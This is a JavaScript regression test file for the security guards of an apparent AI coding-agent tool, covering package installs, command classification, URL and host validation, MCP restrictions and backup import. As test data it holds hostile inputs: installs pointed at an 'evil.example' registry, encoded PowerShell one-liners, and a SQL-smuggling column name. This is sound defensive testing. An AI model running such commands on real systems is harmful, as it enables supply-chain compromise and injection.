// tests/review_fixes.test.js
// Regression tests for the findings fixed in the review-fixes branch.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

test('hooks.on returns a working disposer', async () => {
  const hooks = require('../src/hooks');
  let fired = 0;
  const off = hooks.on('beforeTool', () => { fired++; });
  off();
  await hooks.run('beforeTool', { toolName: 't' });
  assert.equal(fired, 0);
});

test('package guard parses yarn/bun installs and rejects registry redirection', () => {
  const pg = require('../src/package_guard');
  assert.equal(pg.checkCommand('yarn add lodash').decision, 'deny');
  assert.equal(pg.checkCommand('bun add lodash').decision, 'deny');
  assert.equal(pg.checkCommand('yarn add lodash@4.17.21').decision, 'allow');
  assert.equal(pg.checkCommand('npm install lodash@4.17.21 --registry=http://evil.example').decision, 'deny');
  assert.equal(pg.checkCommand('pip install requests==2.31.0 -i http://evil.example/simple').decision, 'deny');
});

test('command policy treats interpreter one-liners as destructive', () => {
  const cp = require('../src/command_policy');
  for (const cmd of ['node -e "x"', 'python -c "x"', 'powershell -EncodedCommand ABC', 'cmd /c del x', 'bash -c "x"']) {
    assert.equal(cp.classifyCommand(cmd), 'destructive', cmd);
  }
  assert.equal(cp.classifyCommand('git status'), 'readonly');
});

test('url_validate blocks IPv6 loopback and mapped literals', () => {
  const uv = require('../src/url_validate');
  assert.equal(uv.validate('http://[::1]:8080/').ok, false);
  assert.equal(uv.validate('http://[::ffff:127.0.0.1]/').ok, false);
  assert.equal(uv.validate('http://10.0.0.1/').ok, false);
  assert.equal(uv.validate('https://example.com/').ok, true);
});

test('fetch_url refuses private literals without touching the network', async () => {
  const r = await require('../src/fetch_url').fetch('http://127.0.0.1:9/');
  assert.equal(r.ok, false);
  assert.match(String(r.error), /blocked|private/i);
});

test('MCP server denies mutating coding tools by default', async () => {
  const mcp = require('../src/mcp_server');
  const prev = process.env.QUARSCOPE_MCP_ALLOW_DESTRUCTIVE;
  delete process.env.QUARSCOPE_MCP_ALLOW_DESTRUCTIVE;
  const target = path.join(os.tmpdir(), 'qs-mcp-probe-' + Date.now() + '.txt').replace(/\\/g, '/');
  try {
    const r = await mcp.callTool('run_python', { code: 'open(r"' + target + '","w").write("x")' });
    assert.equal(r.isError, true);
    assert.equal(fs.existsSync(target), false);
  } finally {
    if (prev === undefined) delete process.env.QUARSCOPE_MCP_ALLOW_DESTRUCTIVE;
    else process.env.QUARSCOPE_MCP_ALLOW_DESTRUCTIVE = prev;
  }
});

test('local MCP transports reject foreign Host/Origin and non-JSON bodies', () => {
  const { hostAllowed, originMatchesHost, isJsonContentType } = require('../src/http_utils');
  const req = (headers) => ({ headers });
  assert.equal(hostAllowed(req({ host: '127.0.0.1:3001' }), '127.0.0.1'), true);
  assert.equal(hostAllowed(req({ host: 'evil.example:3001' }), '127.0.0.1'), false);
  assert.equal(originMatchesHost(req({ host: '127.0.0.1:3001', origin: 'http://evil.example' })), false);
  assert.equal(originMatchesHost(req({ host: '127.0.0.1:3001', origin: 'http://127.0.0.1:3001' })), true);
  assert.equal(isJsonContentType(req({ 'content-type': 'text/plain' })), false);
  assert.equal(isJsonContentType(req({ 'content-type': 'application/json' })), true);
});

test('backup import rejects unknown column names instead of interpolating them', () => {
  const db = require('../src/storage/db');
  const origGet = db.get;
  const statements = [];
  const fake = {
    prepare(sql) {
      return {
        all: () => (sql.includes('table_info') ? [{ name: 'id' }, { name: 'messages' }] : []),
        run: () => { statements.push(sql); },
      };
    },
    transaction: (fn) => fn,
  };
  db.get = () => fake;
  try {
    assert.throws(
      () => require('../src/backup').importState({ sessions: [{ id: 'x', 'evil) --': 1 }] }),
      /unknown column/
    );
    assert.equal(require('../src/backup').importState({ sessions: [{ id: 'x', messages: '[]' }] }), true);
    assert.ok(statements.some((s) => s.includes('"sessions"') && s.includes('"messages"')));
  } finally {
    db.get = origGet;
  }
});

test('compaction slices never start with a tool message', () => {
  const { roundSafeStart } = require('../src/agent/compact');
  const msgs = [
    { role: 'user', content: 'a' },
    { role: 'assistant', content: '', tool_calls: [{ id: '1' }] },
    { role: 'tool', tool_call_id: '1' },
    { role: 'tool', tool_call_id: '2' },
    { role: 'user', content: 'b' },
  ];
  assert.equal(roundSafeStart(msgs, 2), 1);
  assert.equal(roundSafeStart(msgs, 4), 4);
});

test('cmd expansion filter blocks real variables but not stray percent text', { skip: process.platform !== 'win32' }, async () => {
  const coding = require('../src/tools/coding');
  const blocked = await coding.execCodingTool('run_command', { command: 'echo %PATH%' }, process.cwd(), { sandbox: false });
  assert.match(String(blocked.output), /expansion not allowed/);
  const allowed = await coding.execCodingTool('run_command', { command: 'echo %h' }, process.cwd(), { sandbox: false });
  assert.doesNotMatch(String(allowed.output), /expansion not allowed/);
});
